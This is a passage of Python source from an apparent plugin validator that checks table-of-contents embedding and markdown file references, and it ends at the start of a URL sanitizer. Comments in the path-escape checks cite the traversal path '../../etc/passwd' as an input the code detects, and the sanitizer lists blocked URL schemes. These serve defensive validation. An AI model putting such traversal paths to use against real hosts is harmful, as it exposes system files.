    """
    if file_path.name in _TOC_EXEMPT_NAMES:
        return True
    # WHY root-relative: testing the ABSOLUTE parts exempted every file of a
    # plugin that merely sits under a folder named agents/commands/rules (same
    # class as the CPV 5.25.0 hidden-ancestor bug in validate_xref). Only
    # components below the plugin root may exempt a file.
    root = _enclosing_plugin_root(file_path.parent)
    if root is None:
        # No plugin to anchor to: only the immediate folder counts, so
        # `agents/x.md` stays exempt (test_toc_embedding list-item case) while a
        # distant `rules/` ancestor still cannot exempt anything.
        return file_path.parent.name in _TOC_EXEMPT_DIRS
    try:
        rel_dirs = (file_path.parent.resolve() / file_path.name).relative_to(root).parent.parts
    except (ValueError, OSError):
        return False
    return any(part in _TOC_EXEMPT_DIRS for part in rel_dirs)


def validate_toc_embedding(
    md_content: str,
    md_file_path: Path,
    base_dir: Path,
    report: ValidationReport,
    *,
    body_over_token_cap: bool = False,
) -> None:
    """Validate that .md files embed TOCs from referenced .md files.

    When a markdown file links to another .md file, the link should include
    the referenced file's Table of Contents inline, so agents can see what
    content is available before navigating.

    Links can appear anywhere — in paragraphs, headings, or list items.
    Referenced files can be anywhere inside the plugin directory.

    When a link appears inside a list item (bullet or numbered), it may be
    an embedded TOC entry rather than a standalone reference. In that case:
    - If the target has a TOC and the TOC IS embedded after the link: PASSED
    - If the target has a TOC but no TOC copy follows: WARNING (ambiguous)
    - If the target has no TOC and is not exempt: NIT (file should have TOC)

    When a link is NOT in a list item (clear standalone reference):
    - If the target has a TOC and the TOC IS embedded: PASSED
    - If the target has a TOC but not embedded: MINOR (should embed it)
    - If the target has no TOC: skip (separate validation handles it)

    Args:
        md_content: The content of the markdown file being validated
        md_file_path: Path to the markdown file being validated
        base_dir: Base directory for resolving relative references
        report: ValidationReport to add results to
        body_over_token_cap: True when the SKILL.md body already exceeds
            SKILL_BODY_TOKEN_LIMIT. The TOC-completeness findings are then
            demoted from MINOR to NIT (issue #51): embedding MORE TOC content
            into an over-cap SKILL.md only deepens the size MAJOR, so the
            author should see ONE actionable signal (the MAJOR) instead of
            self-contradictory guidance. Never silently dropped.
    """
    lines = md_content.split("\n")
    rel_file = md_file_path.name
    refs_checked = 0
    refs_with_toc = 0
    # Track lines inside fenced code blocks — backtick refs there are skipped
    fenced_lines = _build_fenced_line_set(lines)

    # Issue #51: a SKILL.md over the token cap and the COMPLETE-TOC-embedding
    # rule pull in opposite directions on the SAME file — the TOC rule forces
    # more verbatim content in, the cap punishes size. When the body is already
    # over-cap, demote the TOC-completeness findings to NIT (with an explicit
    # note) so the author resolves the size MAJOR first; the finding is NEVER
    # silently dropped. Under-cap skills keep the full MINOR (rule unchanged).
    _toc_overcap_note = (
        f" (Demoted to NIT: SKILL.md is already over the {SKILL_BODY_TOKEN_LIMIT}-token "
        "body cap — embedding more TOC content would deepen that MAJOR. Resolve the size "
        "MAJOR first; full-TOC embedding is only required for skills under the cap.)"
    )

    def _toc_finding(msg: str, file: str) -> None:
        """Emit a COMPLETE-TOC-embedding finding — MINOR normally, NIT (with an
        explanatory note) when the SKILL.md body already exceeds the token cap."""
        if body_over_token_cap:
            report.nit(msg + _toc_overcap_note, file)
        else:
            report.minor(msg, file)

    # Issue #89: a single reference .md file is frequently LINKED MORE THAN
    # ONCE in one SKILL.md (e.g. once inside the Resources `>` TOC block and
    # again inline in prose). The per-occurrence loop below used to emit one
    # near-identical MINOR (and possibly a "no TOC section" NIT) for EVERY
    # occurrence — ~6 duplicate findings for ONE reference file. Collect the
    # per-occurrence results here and emit AT MOST ONE finding per distinct
    # referenced file AFTER the loop:
    #   * If ANY occurrence fully embeds the TOC, the reference is SATISFIED
    #     (the full TOC appears at least once → the content IS discoverable),
    #     so nothing is emitted for it — this also clears the "TOC'd in
    #     Resources but mentioned inline without a TOC" duplicate.
    #   * Otherwise emit exactly ONE finding using the BEST occurrence (the
    #     one with the highest embedded_count), choosing the list-item vs
    #     standalone message variant per that best occurrence.
    # The dict is keyed on the resolved reference path so two DIFFERENT files
    # that happen to share a basename never collapse into one finding.
    _md_toc_best: dict[str, dict[str, object]] = {}
    # Dedup the "referenced file has no Table of Contents" NIT the same way —
    # one NIT per distinct no-TOC referenced file, no matter how many times it
    # is linked from a list. Keyed on resolved path → display name.
    _md_no_toc_refs: dict[str, str] = {}

    for link_match in _MD_LINK_RE.finditer(md_content):
        link_target = link_match.group(2)

        # Resolve the referenced file path
        ref_path = base_dir / link_target
        if not ref_path.is_file():
            ref_path = md_file_path.parent / link_target
            if not ref_path.is_file():
                continue

        # Only validate .md files
        if ref_path.suffix.lower() != ".md":
            continue

        # Determine if this link is inside a list item (bullet/numbered)
        link_start = link_match.start()
        link_line_num = md_content[:link_start].count("\n")
        line_text = lines[link_line_num] if link_line_num < len(lines) else ""
        is_list_item = bool(_LIST_ITEM_RE.match(line_text))

        # Read the referenced file and extract its TOC
        try:
            ref_content = ref_path.read_text(encoding="utf-8")
        except Exception:
            continue

        toc_headings = extract_toc_headings(ref_content)

        ref_key = str(ref_path.resolve())

        if not toc_headings:
            # Target file has no TOC
            if is_list_item and not _is_toc_exempt(ref_path):
                # The link is in a list item pointing to a file without a TOC.
                # We can't require TOC embedding, but the file itself should
                # have a TOC for progressive discovery. Record once per ref —
                # emitted after the loop so multiple list links to the same
                # no-TOC file produce a single NIT (issue #89).
                _md_no_toc_refs.setdefault(ref_key, ref_path.name)
            # For non-list links or exempt files: skip (no TOC to embed)
            continue

        # Check the TOC headings against the contiguous list block that
        # follows the link (issue #245: a fixed 100-line window could never
        # be satisfied by a long embedded TOC). See _scan_embedded_toc_block
        # for the exact stop rules.
        nearby_text = _scan_embedded_toc_block(lines, link_line_num)

        # Strip inline code backticks from both sides for fuzzy matching —
        # SKILL.md may embed headings with or without backtick formatting
        nearby_lower = nearby_text.lower()
        nearby_no_backticks = nearby_lower.replace("`", "")

        def _heading_matches(heading: str, _nl: str = nearby_lower, _nnb: str = nearby_no_backticks) -> bool:
            h = heading.lower()
            return h in _nl or h.replace("`", "") in _nnb

        embedded_count = sum(1 for heading in toc_headings if _heading_matches(heading))
        total = len(toc_headings)
        satisfied = embedded_count == total

        # Collect the BEST occurrence for this distinct referenced file:
        # satisfied if ANY occurrence fully embeds, otherwise keep the
        # occurrence with the highest embedded_count for the single finding.
        prev = _md_toc_best.get(ref_key)
        if prev is None:
            _md_toc_best[ref_key] = {
                "name": ref_path.name,
                "embedded_count": embedded_count,
                "total": total,
                "is_list_item": is_list_item,
                "satisfied": satisfied,
            }
        else:
            if satisfied:
                prev["satisfied"] = True
            if embedded_count > int(prev["embedded_count"]):  # type: ignore[call-overload]
                prev["embedded_count"] = embedded_count
                prev["total"] = total
                prev["is_list_item"] = is_list_item

    # Emit AT MOST ONE "no Table of Contents" NIT per distinct no-TOC ref.
    for _no_toc_name in _md_no_toc_refs.values():
        report.nit(
            f"Referenced file '{_no_toc_name}' (linked from a list in {rel_file}) has no Table of Contents section. All .md reference files should include a TOC for progressive discovery.",
            rel_file,
        )

    # Emit AT MOST ONE TOC-embedding finding per distinct referenced file.
    # Counters track per-distinct-ref so the final PASSED summary is unchanged.
    for _best in _md_toc_best.values():
        refs_checked += 1
        ref_name = str(_best["name"])
        best_total = int(_best["total"])  # type: ignore[call-overload]
        best_embedded = int(_best["embedded_count"])  # type: ignore[call-overload]
        if bool(_best["satisfied"]):
            # The full TOC appears after at least one of this file's links —
            # the content IS discoverable, so no finding is emitted.
            refs_with_toc += 1
        elif bool(_best["is_list_item"]):
            # Even when the link sits in a list item, a missing-or-partial
            # TOC breaks progressive discovery — the unembedded headings
            # become invisible to agents. The "ambiguous list item could
            # be a TOC title" exception was too generous: in practice it
            # almost always IS a real reference, just formatted as a list
            # entry. Treat it as MINOR (same severity as the standalone
            # branch below). If the line genuinely IS a TOC title rather
            # than a reference, the fix is to drop the markdown link
            # (the message body explains how).
            _toc_finding(
                f"Link to '{ref_name}' in a list entry of {rel_file} "
                f"has {best_embedded}/{best_total} TOC headings "
                f"embedded. SKILL.md must copy the COMPLETE TOC of each "
                f"referenced .md file verbatim immediately after its link — "
                f"no exceptions, no summaries, no partial lists. Any missing "
                f"TOC entry will never be discovered by the progressive "
                f"discovery algorithm — that content becomes invisible to "
                f"agents. If this is a reference, embed all "
                f"{best_total} headings exactly as they appear in "
                f"'{ref_name}'. If the TOC is too long to embed, the "
                f"fix is in the reference file, NOT in SKILL.md: (1) drop "
                f"sections that are not worth discovering (then the TOC "
                f"shrinks naturally), or (2) merge granular subsections "
                f"into fewer, more encompassing headings (same coverage, "
                f"fewer entries). Either the content is worth discovering "
                f"(embed the full TOC) or it is not (remove it from the "
                f"reference file's TOC). If this is a TOC title rather "
                f"than a reference, avoid markdown links to prevent the "
                f"ambiguity.",
                rel_file,
            )
        else:
            # Clear standalone reference — full TOC must be embedded
            _toc_finding(
                f"Reference to '{ref_name}' in {rel_file} has "
                f"{best_embedded}/{best_total} TOC headings embedded. "
                f"SKILL.md must copy the COMPLETE TOC of each referenced .md "
                f"file verbatim immediately after its link — no exceptions, "
                f"no summaries, no partial lists. Any missing TOC entry will "
                f"never be discovered by the progressive discovery algorithm "
                f"— that content becomes invisible to agents. Embed all "
                f"{best_total} headings exactly as they appear in "
                f"'{ref_name}'. If the TOC is too long to embed, the "
                f"fix is in the reference file, NOT in SKILL.md: (1) drop "
                f"sections that are not worth discovering (then the TOC "
                f"shrinks naturally), or (2) merge granular subsections "
                f"into fewer, more encompassing headings (same coverage, "
                f"fewer entries). Either the content is worth discovering "
                f"(embed the full TOC) or it is not (remove it from the "
                f"reference file's TOC).",
                rel_file,
            )

    # --- Backtick reference detection ---
    # Build set of files already checked via proper markdown links to avoid
    # double-counting TOC embedding checks.
    already_checked_files: set[str] = set()
    for link_match in _MD_LINK_RE.finditer(md_content):
        link_target = link_match.group(2)
        ref_path = base_dir / link_target
        if not ref_path.is_file():
            ref_path = md_file_path.parent / link_target
        if ref_path.is_file():
            already_checked_files.add(str(ref_path.resolve()))

    for bt_match in _BACKTICK_REF_RE.finditer(md_content):
        bt_path_str = bt_match.group(1)

        # Issue #16 category C: skip npm-package shapes — `@scope/name`,
        # `name@version`, `id/version` are NOT filesystem paths.
        if is_npm_package_shape(bt_path_str):
            continue

        # Determine the line number of this backtick reference
        bt_start = bt_match.start()
        bt_line_num = md_content[:bt_start].count("\n")

        # Skip if inside a fenced code block
        if bt_line_num in fenced_lines:
            continue

        # Issue #16 category F: skip references that target UNTRACKED content
        # under a CPV-defined vendored dir name (external/, vendor/,
        # node_modules/, ...). Tracked content is never skipped (task G).
        # Task G (4d): is_vendored_path takes a path relative to the PLUGIN root
        # (that is the root whose git index decides "tracked"). base_dir is a
        # skill/agent dir, so re-anchor the reference on the enclosing plugin
        # root; with no plugin root found nothing is skipped.
        if _ref_is_vendored(bt_path_str, base_dir):
            continue

        # Resolve the referenced file path (same logic as markdown links)
        ref_path = base_dir / bt_path_str
        if not ref_path.is_file():
            ref_path = md_file_path.parent / bt_path_str
            if not ref_path.is_file():
                continue

        # Issue #58 class 3c: a backtick ref that resolves to the file being
        # scanned ITSELF is the author naming their own file generically in
        # prose (e.g. "we scan every `SKILL.md` under skills/"), never a
        # cross-file navigation reference — the TOC-embedding rule does not
        # apply, so demanding a markdown link would be a false positive. A bare
        # `SKILL.md` inside a skills/<name>/SKILL.md resolves to itself via the
        # md_file_path.parent fallback above. Real cross-file refs (a sibling
        # `notes.md`, a `references/foo.md`) resolve to a DIFFERENT file and
        # still fire — this guard is narrow, only self-references are skipped.
        if ref_path.resolve() == md_file_path.resolve():
            continue

        # Only validate .md files (already enforced by regex, but be safe)
        if ref_path.suffix.lower() != ".md":
            continue

        # Always report MINOR for the backtick format itself — backtick
        # references are invisible to the TOC embedding algorithm and
        # agents cannot discover the referenced content.
        report.minor(
            f"Reference to '{ref_path.name}' in {rel_file} uses backtick format (`{bt_path_str}`) instead of a markdown link. Use [{ref_path.stem}]({bt_path_str}) so progressive discovery can find it — backtick references are invisible to the TOC embedding algorithm.",
            rel_file,
        )

        # If this file was already checked via a proper markdown link,
        # skip the TOC embedding check (avoid double-counting)
        resolved = str(ref_path.resolve())
        if resolved in already_checked_files:
            continue

        # Read the referenced file and extract its TOC
        try:
            ref_content = ref_path.read_text(encoding="utf-8")
        except Exception:
            continue

        toc_headings = extract_toc_headings(ref_content)

        if not toc_headings:
            # No TOC in the backtick-referenced file — nothing more to check
            already_checked_files.add(resolved)
            continue

        refs_checked += 1

        # Same contiguous-list block as the markdown-link branch (issue #245).
        nearby_text = _scan_embedded_toc_block(lines, bt_line_num)

        nearby_lower_bt = nearby_text.lower()
        nearby_no_bt = nearby_lower_bt.replace("`", "")

        # Bind the per-iteration haystacks as default args so the closure does
        # not capture the loop variables by reference (it is called immediately
        # below, so there is no live bug — this makes the non-capture explicit).
        def _bt_heading_matches(heading: str, _lower: str = nearby_lower_bt, _no_bt: str = nearby_no_bt) -> bool:
            h = heading.lower()
            return h in _lower or h.replace("`", "") in _no_bt

        embedded_count = sum(1 for heading in toc_headings if _bt_heading_matches(heading))

        if embedded_count == len(toc_headings):
            refs_with_toc += 1
        else:
            # TOC not fully embedded — report missing embedding as separate MINOR
            _toc_finding(
                f"Backtick reference to '{ref_path.name}' in {rel_file} has "
                f"{embedded_count}/{len(toc_headings)} TOC headings embedded. "
                f"Convert to a markdown link and copy the COMPLETE TOC of the "
                f"referenced file verbatim immediately after the link — no "
                f"exceptions, no summaries, no partial lists. Any missing TOC "
                f"entry will never be discovered by the progressive discovery "
                f"algorithm — that content becomes invisible to agents. "
                f"Embed all {len(toc_headings)} headings exactly as they "
                f"appear in '{ref_path.name}'. If the TOC is too long to "
                f"embed, the fix is in the reference file, NOT in SKILL.md: "
                f"(1) drop sections that are not worth discovering (then the "
                f"TOC shrinks naturally), or (2) merge granular subsections "
                f"into fewer, more encompassing headings (same coverage, "
                f"fewer entries). Either the content is worth discovering "
                f"(embed the full TOC) or it is not (remove it from the "
                f"reference file's TOC).",
                rel_file,
            )

        # Track so we don't double-check if the same file appears again
        already_checked_files.add(resolved)

    if refs_checked > 0 and refs_with_toc == refs_checked:
        report.passed(
            f"All {refs_checked} referenced .md files have TOC embedded in {rel_file}",
            rel_file,
        )


# A URL scheme prefix (`claude-cli://x`, `vscode://x`): a link target with one
# is a URL, never a local file (#246). Why: scheme length >= 2 so a Windows drive
# (`C://x`) is not taken for a URL, and `file:` is excluded because a file: target
# IS a local file and must keep being checked.
_URL_SCHEME_RE = re.compile(r"^(?!file:)[a-z][a-z0-9+.-]+://", re.IGNORECASE)


# Why: #246 - link text that opens a JS object literal (`{ key: ...`) is JSX/MDX
# code, not link text. Needs `{`, an identifier or quoted key, then `:` so that
# template-style text such as `{config}: options` is still a real link.
_JS_OBJECT_LITERAL_RE = re.compile(r"\s*\{\s*[\"']?[\w$-]+[\"']?\s*:")


def _fence_run(line: str) -> tuple[str, int, str] | None:
    """Return (fence char, run length, rest of line) if `line` starts a fence, else None.

    Why: ANY leading-space indentation is accepted. CommonMark measures the 0-3
    spaces from the list content column, and CPV docs put fences under indented
    numbered steps, so a fixed 3-space cap would stop stripping them.
    """
    body = line.lstrip(" ")
    char = body[:1]
    if char not in ("`", "~"):
        return None
    run = len(body) - len(body.lstrip(char))
    if run < 3:
        return None
    return char, run, body[run:]


def _strip_fenced_blocks(content: str) -> str:
    """Blank fenced code blocks (``` and ~~~) using the CommonMark fence rule.

    Why (#246): a closing fence uses the same character as the opener, is at
    least as long (so ``` nested in ```` does not end it), may carry trailing
    whitespace or a CR (CRLF files), and a backtick fence whose info string
    holds a backtick is not a fence. An UNCLOSED opener is left as plain text,
    never stripped to EOF: a stray fence must not blind the check to the rest
    of the file (fail-safe toward checking). Block lines become empty lines.
    """
    lines = content.split("\n")
    out = list(lines)
    # Why: once an opener of run r found no closer, any later opener of the same
    # char with run >= r cannot have one either (its closer would also have closed
    # the first). Remembering that keeps many unclosed openers linear, not O(n^2).
    no_closer_from: dict[str, int] = {}
    i = 0
    while i < len(lines):
        opener = _fence_run(lines[i].rstrip("\r"))
        if opener is None or (opener[0] == "`" and "`" in opener[2]):
            i += 1
            continue
        char, run, _rest = opener
        if run >= no_closer_from.get(char, run + 1):
            i += 1
            continue
        close = None
        for j in range(i + 1, len(lines)):
            closer = _fence_run(lines[j].rstrip())
            if closer and closer[0] == char and closer[1] >= run and not closer[2].strip():
                close = j
                break
        if close is None:
            no_closer_from[char] = run
            i += 1
            continue
        for k in range(i, close + 1):
            out[k] = ""
        i = close + 1
    return "\n".join(out)


def validate_md_file_paths(
    md_file: Path,
    plugin_root: Path,
    report: ValidationReport,
    *,
    skip_patterns: set[str] | None = None,
    is_reference_doc: bool = False,
) -> None:
    """Validate that file paths referenced in a markdown file exist on disk.

    Extracts paths from:
    1. Markdown links: [text](path) where path doesn't start with http/#
    2. Backtick references that look like file paths: `path/to/file.ext`
    3. Fenced code block references are SKIPPED (too many false positives)

    Paths are resolved relative to the .md file's parent directory first,
    then relative to plugin_root.

    Args:
        is_reference_doc: If True, this file is a reference/fix guide that
            describes the USER's plugin structure. Plugin-internal backtick
            paths are downgraded from MINOR to WARNING since they describe
            the target plugin, not this plugin.
    """
    try:
        content = md_file.read_text(encoding="utf-8")
    except Exception:
        return

    if skip_patterns is None:
        skip_patterns = set()

    rel_md = str(md_file.relative_to(plugin_root)) if md_file.is_relative_to(plugin_root) else md_file.name

    # Resolved ONCE (not per link): plugin_root is invariant for the duration
    # of the scan. The try/except is load-bearing: a broken-symlink plugin_root
    # must fail safe (None => helper flags every check as an escape), never
    # crash the whole markdown-path phase at function entry.
    try:
        _plugin_root_resolved: Path | None = plugin_root.resolve()
    except (OSError, RuntimeError):
        _plugin_root_resolved = None

    def _escapes_plugin_root(resolved: Path) -> bool:
        """TRDD-CXMOFQ7L: True when resolved sits OUTSIDE plugin_root.

        A plain-relative target can climb out with a ".." segment (e.g.
        "../../etc/passwd"), and an absolute target ignores plugin_root
        altogether (pathlib drops the left operand), so the existence check
        would read a HOST file as present. resolve() follows symlinks so a
        symlinked escape cannot mask it. A symlink loop makes resolve() raise
        OSError/RuntimeError -> fail safe as an escape (a path a security
        checker cannot resolve must never be read as "present").
        """
        try:
            if _plugin_root_resolved is None:
                return True
            return not resolved.resolve().is_relative_to(_plugin_root_resolved)
        # ValueError (Lane C review C7): an embedded NUL in a link makes resolve() raise; C7
        # resolves every link before the template skip, so it must fail safe here, not crash.
        except (OSError, RuntimeError, ValueError):
            return True

    def _target_escapes(md_relative: Path, chosen: Path) -> bool:
        """TRDD-CXMOFQ7L (narrowed): True when a reference must be reported as an escape.

        Three cases, any one suffices:
        1. the md-relative candidate (the path as written, read from the .md
           folder) resolves outside plugin_root — `../../x` climbing out, or an
           absolute target;
        2. the chosen candidate EXISTS and resolves outside plugin_root — a
           fallback or a symlink that lands on a host file must never be read
           as present;
        3. resolve() fails (a symlink loop) — fail safe as an escape.
        Judging only the chosen candidate was wrong: the fallbacks
        (plugin_root/<path>, plugin_root/skills/<path>/SKILL.md) put the `..`
        segments on a different base, so a MISSING file that is inside the
        plugin relative to the .md was reported as an escape (WARNING ->
        MINOR on a real plugin) instead of a broken reference.
        """
        if _escapes_plugin_root(md_relative):
            return True
        try:
            if not chosen.exists():
                # Still resolve it: a loop raises here and fails safe below.
                chosen.resolve()
                return False
        except (OSError, RuntimeError, ValueError):
            return True
        return _escapes_plugin_root(chosen)

    # Strip fenced code blocks to avoid false positives from example code
    # Match ```...``` blocks (including with language specifier)
    # Why: #246 - the old ```...``` regex ignored ~~~ fences and mis-paired a
    # ```-fence nested inside a longer (````) fence, so links shown as examples
    # inside such fences were reported as broken (CommonMark fence rule instead).
    content_no_codeblocks = _strip_fenced_blocks(content)

    # 1. Extract markdown link targets: [text](path)
    # Skip: URLs (http/https/mailto), anchors (#), empty
    md_link_re = re.compile(r"\[([^\]]*)\]\(([^)]+)\)")

    # 2. Extract backtick file path references: `path/to/file.ext`
    # Only match if it looks like a real file path (has extension or path separator)
    backtick_path_re = re.compile(r"(?<!`)``?([^`\n]+\.\w{1,10})``?(?!`)")

    checked_paths: set[str] = set()

    def _is_template_or_example_path(path: str) -> bool:
        """Return True if path looks like a documentation template/example, not a real reference."""
        # Template variables: {var}, <placeholder>, $VAR, YYYYMMDD
        if re.search(r"[{}<>]|\$\w|YYYY|placeholder|my-plugin|my-agent|my-skill|your-", path, re.IGNORECASE):
            return True
        # Glob patterns: *.md, **/*.py
        if "*" in path:
            return True
        # Regex-like patterns (contain special regex chars that aren't path chars)
        if re.search(r"[?!\\^|+\[\]]", path):
            return True
        # Shell commands: chmod, ls, cat, shellcheck, ruff, mypy, npx, etc.
        if re.match(
            r"^(chmod|ls|cat|mkdir|rm|cp|mv|git|uv|pip|npm|bun|curl|wget|shellcheck|ruff|mypy|npx|deno|node|python|python3)\s",
            path,
        ):
            return True
        # Paths starting with ~ (user home dir references in docs)
        if path.startswith("~"):
            return True
        # Generic example paths used in documentation (other-file, subfolder/file, docs_dev/, etc.)
        if re.match(r"^\.\./(other|example|some)", path) or re.match(
            r"^(subfolder|subdir|folder|other|docs_dev|scripts_dev|tests_dev)/", path
        ):
            return True
        # Example filenames commonly used in documentation (foo, bar, run, test, etc.)
        basename = path.rsplit("/", 1)[-1].split(".")[0] if "/" in path else ""
        if basename in ("foo", "bar", "baz", "run", "test", "example", "sample", "demo", "my", "your"):
            return True
        # Paths referencing common config files that may not exist in this plugin
        # but are referenced as documentation examples
        if re.match(r"^\.?/?\.(vscode|docker|github|claude)/", path) or re.match(
            r"^\./(vscode|docker|github|claude)/", path
        ):
            return True
        return False

    for match in md_link_re.finditer(content_no_codeblocks):
        # Why: #246 - `[{ id: ... }](x)` is a JS/JSX object literal, not a link.
        if _JS_OBJECT_LITERAL_RE.match(match.group(1)):
            continue
        raw_path = match.group(2).strip()
        # Skip URLs, anchors, mailto, data URIs
        if raw_path.startswith(("http://", "https://", "#", "mailto:", "data:", "tel:")):
            continue
        # Why: #246 - `claude-cli://...` (any `scheme://`) is a URL, not a file;
        # an unknown scheme was resolved against the filesystem and reported.
        if _URL_SCHEME_RE.match(raw_path):
            continue
        # Strip anchor from path (e.g., "file.md#section" -> "file.md")
        path_no_anchor = raw_path.split("#")[0].strip()
        if not path_no_anchor:
            continue
        # Skip template/example paths and caller-specified patterns.
        # Lane C review C7 (TRDD-CXMOFQ7L): both skips match text the scanned plugin chooses
        # (`../other/`, `../example/`, `~/`, a `foo` basename, `${`, `node_modules/`), so neither
        # may hide a link that climbs OUT of the plugin root: a link whose md-relative target
        # escapes is never skipped here and reaches the escape row below.
        if not _escapes_plugin_root(md_file.parent / path_no_anchor) and (
            _is_template_or_example_path(path_no_anchor) or any(pat in path_no_anchor for pat in skip_patterns)
        ):
            continue
        if path_no_anchor in checked_paths:
            continue
        checked_paths.add(path_no_anchor)

        # Try resolving: first relative to .md file, then relative to plugin root
        resolved = md_file.parent / path_no_anchor
        if not resolved.exists():
            resolved = plugin_root / path_no_anchor
        # TRDD-CXMOFQ7L: flag a target that resolves outside plugin_root (see
        # _target_escapes) — a ".." segment, or an absolute target, would
        # otherwise be reported as present when the host file exists. A
        # missing target that stays inside relative to the .md keeps the
        # "Broken file reference" row below. The message names the link as
        # written only, never the resolved absolute host path (home folder,
        # temp dir), which must not land in a report.
        if _target_escapes(md_file.parent / path_no_anchor, resolved):
            report.minor(
                f"Path escapes plugin root: [{path_no_anchor}] in {rel_md} — "
                f"the target resolves outside the plugin directory.",
                rel_md,
            )
            continue
        if not resolved.exists():
            report.minor(
                f"Broken file reference: [{path_no_anchor}] in {rel_md} — "
                f"file not found. Two legitimate fixes: (1) if the "
                f"reference is meant to be real, create the missing file "
                f"or correct the path; (2) if it's a prose example/"
                f"placeholder, convert the path to a template-exempt "
                f"form the validator recognises — wrap in braces like "
                f"`{{path}}`, angle brackets like `<path>`, use a known "
                f"placeholder prefix (`my-`, `your-`, `foo`, `bar`, "
                f"`example`, `placeholder`), or put the whole snippet "
                f"inside a triple-backtick fenced code block (fenced "
                f"content is stripped before the broken-reference "
                f"check).",
                rel_md,
            )
        else:
            report.passed(
                f"File reference OK: {path_no_anchor} ({rel_md})",
                rel_md,
            )

    for match in backtick_path_re.finditer(content_no_codeblocks):
        raw_path = match.group(1).strip()
        # Only check paths that contain a directory separator (skip bare filenames
        # that are likely code identifiers like `json.loads` or `sys.argv`)
        if "/" not in raw_path and "\\" not in raw_path:
            continue
        # Skip URLs that somehow ended up in backticks
        if raw_path.startswith(("http://", "https://")):
            continue
        # Skip shell commands, env vars, flags
        if raw_path.startswith(("$", "--", "-")):
            continue
        # Skip template/example paths and caller-specified patterns
        if _is_template_or_example_path(raw_path):
            continue
        if any(pat in raw_path for pat in skip_patterns):
            continue
        if raw_path in checked_paths:
            continue
        checked_paths.add(raw_path)

        # Skip paths that contain spaces — likely error messages, not actual paths
        if " " in raw_path:
            continue
        # Skip absolute system paths used as examples in docs (e.g., /usr/local/bin/script.sh)
        if raw_path.startswith("/"):
            continue

        # Strip leading ./ properly (remove only the prefix "./" not individual chars)
        clean_path = raw_path
        while clean_path.startswith("./"):
            clean_path = clean_path[2:]

        # Skip paths under gitignored directories (runtime artifacts, dev folders)
        if any(clean_path.startswith(p) or f"/{p}" in clean_path for p in _GITIGNORED_DIR_PATTERNS):
            continue

        # Well-known plugin structure paths — standard paths every plugin doc references
        well_known_plugin_paths = {
            ".claude-plugin/plugin.json",
            ".claude-plugin/marketplace.json",
            "hooks/hooks.json",
            ".mcp.json",
            ".lsp.json",
            "settings.json",
        }
        if raw_path in well_known_plugin_paths or clean_path in well_known_plugin_paths:
            continue

        # Determine if this path looks like it references a file inside the plugin
        # (starts with a known plugin component directory like scripts/, commands/,
        # agents/, skills/, references/, hooks/, or a plugin config file). A path
        # under one of these dirs that does NOT resolve is a genuine broken
        # internal reference (e.g. `references/contract-validator.md` pointing at
        # a file the plugin forgot to ship) → MINOR.
        #
        # Issue #131 (2026-06-17): `docs/` and `docs_dev/` are NOT plugin-internal
        # COMPONENT dirs — `docs/...` (and `src/...`) overwhelmingly name a path in
        # the USER's project that the skill READS as INPUT (`reads docs/product/prd.md`,
        # `if docs/product/prd.md exists, read it`), not a file the plugin itself
        # ships. Classifying them internal flagged every such documented input path
        # as a broken plugin ref. They are deliberately OMITTED from this tuple so
        # an unresolved `docs/...`/`src/...` backtick path falls through to the
        # ambiguous-prose branch below (skipped unless it carries explicit `./`/`../`
        # relative-link intent). A REAL broken internal ref under a COMPONENT dir
        # still fires; a documented user-project input path no longer does.
        plugin_internal_prefixes = (
            "scripts/",
            "commands/",
            "agents/",
            "skills/",
            "references/",
            "hooks/",
            "rules/",
            "templates/",
            ".claude-plugin/",
            "claude-plugin/",
        )
        is_plugin_internal = clean_path.startswith(plugin_internal_prefixes)

        # Issue #30 (v2.98.0): also try plugin_root/skills/<clean_path> and
        # plugin_root/skills/<clean_path>/SKILL.md so cross-references to
        # sibling skills (typed as bare slug like `amvcp-modal-comments` or
        # `amvcp-modal-comments/SKILL.md`) resolve correctly instead of
        # falling through to the WARNING branch. The bare-slug case requires
        # the `/` heuristic earlier to skip it, so by the time we get here
        # the path already has a slash — but a leading-component slug like
        # `amvcp-wf-archetypes/SKILL.md` was the actual reported shape.
        resolved = md_file.parent / clean_path
        if not resolved.exists():
            resolved = plugin_root / clean_path
        if not resolved.exists():
            # Sibling-skill fallback: try interpreting the path as a
            # `skills/`-relative reference.
            resolved = plugin_root / "skills" / clean_path
        if not resolved.exists():
            # Bare-slug skill reference (after stripping common suffixes):
            # `<slug>` → `skills/<slug>/SKILL.md`.
            resolved = plugin_root / "skills" / clean_path / "SKILL.md"
        # TRDD-CXMOFQ7L: the same ".." escape gap as the md-link loop — a
        # backtick path like `../../etc/passwd` resolves outside plugin_root
        # and would otherwise report as an OK/present reference. Judged by
        # _target_escapes (the md-relative candidate, or the chosen one only
        # when it EXISTS outside), so a missing in-plugin path whose fallback
        # candidate climbs out stays a broken-path WARNING. The message names
        # the path as written only: the resolved target is an absolute HOST
        # path (home folder, temp dir) and must not land in a report.
        if _target_escapes(md_file.parent / clean_path, resolved):
            report.minor(
                f"Path escapes plugin root: `{raw_path}` in {rel_md} — "
                f"the target resolves outside the plugin directory.",
                rel_md,
            )
            continue
        if resolved.exists():
            report.passed(
                f"Backtick path OK: `{raw_path}` ({rel_md})",
                rel_md,
            )
        elif is_reference_doc:
            # Reference/command docs describe the USER's plugin structure, not this plugin —
            # unresolved paths are expected and not a problem
            continue
        elif is_plugin_internal:
            # Path clearly references a plugin directory in a non-reference doc — real broken reference
            report.minor(
                f"Broken backtick path: `{raw_path}` in {rel_md} — file not found in plugin",
                rel_md,
            )
        else:
            # Issues #96/#99: a BARE backtick code-span like `lib/x.ts`,
            # `design/requirements/index.json`, or `design/pdr/GUUID-…md` is
            # ambiguous documentation — a cross-repo source pointer, a
            # runtime-output path, or a template/example filename — NOT an
            # in-repo link. Only treat a backtick path as an in-repo broken-link
            # candidate when it carries explicit relative-link intent (a leading
            # `./` or `../`). Markdown LINK syntax `[text](path)` is handled by
            # the separate md_link_re loop above and STILL fires (e.g. a broken
            # `[x](./does-not-exist.md)` → MINOR). A bare cross-repo / output /
            # placeholder prose token is left unflagged.
            if raw_path.startswith(("./", "../")):
                report.warning(
                    f"Possible broken backtick path: `{raw_path}` in {rel_md}",
                    rel_md,
                )
            # else: bare ambiguous path in prose — not an in-repo link, skip.


def _sanitize_url(url: str) -> str | None:
    """Sanitize a URL before making HTTP requests.

    Returns the sanitized URL, or None if the URL is unsafe.
    Prevents SSRF, command injection, and other URL-based attacks.
    """
    from urllib.parse import urlparse

    # Only allow http/https schemes — block file://, ftp://, javascript:, data:, etc.
